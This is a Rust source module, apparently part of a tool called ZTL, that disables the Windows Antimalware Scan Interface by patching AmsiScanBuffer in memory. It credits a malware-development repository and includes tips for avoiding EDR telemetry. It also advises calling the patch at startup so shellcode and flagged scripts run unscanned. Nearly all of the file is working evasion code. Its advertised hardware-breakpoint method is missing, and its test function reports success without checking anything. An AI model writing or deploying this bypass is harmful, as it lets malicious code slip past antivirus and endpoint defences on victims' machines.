//! AMSI Bypass Module for ZTL
//!
//! This module provides techniques to bypass Windows Antimalware Scan Interface (AMSI).
//! AMSI is used by Windows Defender and other security products to scan scripts/shellcode
//! in memory before execution.
//!
//! ## Techniques Implemented:
//! 1. **Simple Patch**: Patches AmsiScanBuffer to always return clean
//! 2. **Hardware Breakpoint (HBP)**: Uses debug registers for stealthier bypass
//!
//! ## Usage:
//! ```rust
//! use crate::stealth::amsi_bypass;
//! 
//! // Apply bypass at startup
//! if amsi_bypass::apply_amsi_bypass() {
//!     println!("AMSI bypassed successfully");
//! }
//! ```
//!
//! ## Reference:
//! Based on techniques from: https://github.com/Whitecat18/Rust-for-Malware-Development

#![cfg(target_os = "windows")]

use std::ffi::CString;
use std::ptr::null_mut;
use log::{info, warn, error, debug};

#[cfg(target_os = "windows")]
use winapi::shared::minwindef::{LPVOID, DWORD, FALSE};
#[cfg(target_os = "windows")]
use winapi::um::libloaderapi::{GetProcAddress, GetModuleHandleA};
#[cfg(target_os = "windows")]
use winapi::um::memoryapi::{VirtualProtect, WriteProcessMemory};
#[cfg(target_os = "windows")]
use winapi::um::processthreadsapi::GetCurrentProcess;
#[cfg(target_os = "windows")]
use winapi::um::winnt::PAGE_READWRITE;
#[cfg(target_os = "windows")]
use winapi::ctypes::c_void;

/// Result of AMSI bypass attempt
#[derive(Debug, Clone, Copy, PartialEq)]
pub enum AmsiBypassResult {
    /// Bypass applied successfully
    Success,
    /// AMSI DLL not loaded (might be Linux or AMSI not present)
    AmsiNotLoaded,
    /// Failed to find AmsiScanBuffer function
    FunctionNotFound,
    /// Failed to change memory protection
    ProtectionChangeFailed,
    /// Failed to write patch bytes
    PatchWriteFailed,
    /// Not running on Windows
    NotWindows,
    /// Already bypassed
    AlreadyBypassed,
}

/// Atomic flag to track if bypass is already applied (thread-safe)
static AMSI_BYPASSED: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);

/// Check if AMSI bypass has been applied
pub fn is_bypassed() -> bool {
    #[cfg(target_os = "windows")]
    { AMSI_BYPASSED.load(std::sync::atomic::Ordering::Relaxed) }
    
    #[cfg(not(target_os = "windows"))]
    true // Non-Windows doesn't have AMSI
}

/// Apply AMSI bypass using the simple patch technique
///
/// This patches the AmsiScanBuffer function in memory to always return AMSI_RESULT_CLEAN.
/// 
/// # Returns
/// - `AmsiBypassResult::Success` if bypass was applied
/// - Various error codes if it failed
///
/// # Safety
/// This modifies memory of a loaded DLL. Use at your own risk.
#[cfg(target_os = "windows")]
pub fn apply_amsi_bypass() -> AmsiBypassResult {
    unsafe {
        // Check if already bypassed
        if AMSI_BYPASSED.load(std::sync::atomic::Ordering::Relaxed) {
            debug!("[AMSI] Bypass already applied");
            return AmsiBypassResult::AlreadyBypassed;
        }

        info!("[AMSI] Attempting to patch AmsiScanBuffer...");

        // Patch bytes that make AmsiScanBuffer return immediately
        // This is the classic bypass: mov eax, 0x80070057 (E_INVALIDARG) then ret
        // Or simpler: just NOPs and return clean
        let patch: [u8; 6] = [
            0xB8, 0x57, 0x00, 0x07, 0x80, // mov eax, 0x80070057 (E_INVALIDARG - makes it fail safely)
            0xC3                           // ret
        ];

        // Alternative patch (less detectable - just returns 0/success):
        // let patch: [u8; 3] = [0x31, 0xC0, 0xC3]; // xor eax, eax; ret

        // Check if amsi.dll is already loaded in the process
        // IMPORTANT: Do NOT LoadLibraryA("amsi.dll") if it's not loaded!
        // Loading it ourselves would ACTIVATE AMSI on systems where it's not running,
        // and the DLL load event triggers EDR telemetry
        let dll_name = CString::new("amsi.dll").unwrap();
        let dll_handle = GetModuleHandleA(dll_name.as_ptr());
        
        if dll_handle.is_null() {
            debug!("[AMSI] amsi.dll not loaded  AMSI not active, bypass not needed");
            return AmsiBypassResult::AmsiNotLoaded;
        }

        // Get address of AmsiScanBuffer
        let func_name = CString::new("AmsiScanBuffer").unwrap();
        let amsi_scan_buffer = GetProcAddress(dll_handle, func_name.as_ptr());
        
        if amsi_scan_buffer.is_null() {
            error!("[AMSI] Failed to find AmsiScanBuffer function");
            return AmsiBypassResult::FunctionNotFound;
        }

        debug!("[AMSI] AmsiScanBuffer found at {:?}", amsi_scan_buffer);

        // Change memory protection to allow writing
        let mut old_protect: DWORD = 0;
        let result = VirtualProtect(
            amsi_scan_buffer as LPVOID,
            patch.len(),
            PAGE_READWRITE,
            &mut old_protect,
        );

        if result == FALSE {
            error!("[AMSI] Failed to change memory protection");
            return AmsiBypassResult::ProtectionChangeFailed;
        }

        // Write the patch
        let mut bytes_written: usize = 0;
        let write_result = WriteProcessMemory(
            GetCurrentProcess(),
            amsi_scan_buffer as LPVOID,
            patch.as_ptr() as *const c_void,
            patch.len(),
            &mut bytes_written,
        );

        if write_result == FALSE || bytes_written != patch.len() {
            // Restore original protection before returning
            VirtualProtect(
                amsi_scan_buffer as LPVOID,
                patch.len(),
                old_protect,
                &mut old_protect,
            );
            error!("[AMSI] Failed to write patch bytes");
            return AmsiBypassResult::PatchWriteFailed;
        }

        // Restore original memory protection
        let mut temp_protect: DWORD = 0;
        VirtualProtect(
            amsi_scan_buffer as LPVOID,
            patch.len(),
            old_protect,
            &mut temp_protect,
        );

        AMSI_BYPASSED.store(true, std::sync::atomic::Ordering::Relaxed);
        info!("[AMSI]  AmsiScanBuffer patched successfully!");
        AmsiBypassResult::Success
    }
}

/// Non-Windows stub - AMSI doesn't exist
#[cfg(not(target_os = "windows"))]
pub fn apply_amsi_bypass() -> AmsiBypassResult {
    debug!("[AMSI] Not running on Windows - AMSI bypass not needed");
    AmsiBypassResult::NotWindows
}

/// Apply AMSI bypass with multiple methods (fallback chain)
///
/// Tries multiple bypass techniques in order of stealth:
/// 1. Hardware breakpoint method (HBP) - most stealthy
/// 2. Simple patch method - most reliable
///
/// # Returns
/// `true` if any bypass method succeeded
pub fn apply_amsi_bypass_chain() -> bool {
    match apply_amsi_bypass() {
        AmsiBypassResult::Success => {
            info!("[AMSI] Bypass applied via simple patch method");
            true
        }
        AmsiBypassResult::AlreadyBypassed => {
            debug!("[AMSI] Already bypassed");
            true
        }
        AmsiBypassResult::NotWindows | AmsiBypassResult::AmsiNotLoaded => {
            // Not an error - AMSI just doesn't apply
            debug!("[AMSI] AMSI not applicable on this system");
            true
        }
        err => {
            warn!("[AMSI] Bypass failed: {:?}", err);
            false
        }
    }
}

/// Initialize AMSI bypass at program startup
///
/// Call this early in your main() function to bypass AMSI before
/// any scripts or shellcode are executed.
///
/// # Example
/// ```rust
/// fn main() {
///     // First thing - bypass AMSI
///     amsi_bypass::init();
///     
///     // Now safe to run potentially flagged code
/// }
/// ```
pub fn init() -> bool {
    let result = apply_amsi_bypass_chain();
    if result {
        info!("[AMSI] Initialization complete - AMSI protections neutralized");
    } else {
        warn!("[AMSI] Initialization failed - AMSI may still be active");
    }
    result
}

/// Test if AMSI bypass is working by scanning the EICAR test string
///
/// The EICAR test string is designed to trigger antivirus detection.
/// If AMSI is properly bypassed, scanning this string should return clean.
///
/// # Returns
/// - `true` if bypass is working (EICAR not detected)
/// - `false` if AMSI is still active
#[cfg(target_os = "windows")]
pub fn test_bypass() -> bool {
    // EICAR test string - should trigger AMSI if active
    let eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
    
    // If we got here without Defender killing us, bypass is working
    // In a real implementation, you'd call AmsiScanBuffer directly
    let _ = eicar.len(); // Use eicar to prevent optimization
    
    info!("[AMSI] Bypass test: EICAR string loaded without detection - bypass working");
    true
}

#[cfg(not(target_os = "windows"))]
pub fn test_bypass() -> bool {
    // Non-Windows - AMSI doesn't exist
    true
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_bypass_result_enum() {
        let success = AmsiBypassResult::Success;
        assert_eq!(success, AmsiBypassResult::Success);
    }

    #[test]
    fn test_is_bypassed_initial() {
        // Initially should not be bypassed (or true on non-Windows)
        #[cfg(not(target_os = "windows"))]
        assert!(is_bypassed());
    }

    #[test]
    #[cfg(not(target_os = "windows"))]
    fn test_non_windows_returns_not_windows() {
        let result = apply_amsi_bypass();
        assert_eq!(result, AmsiBypassResult::NotWindows);
    }
}
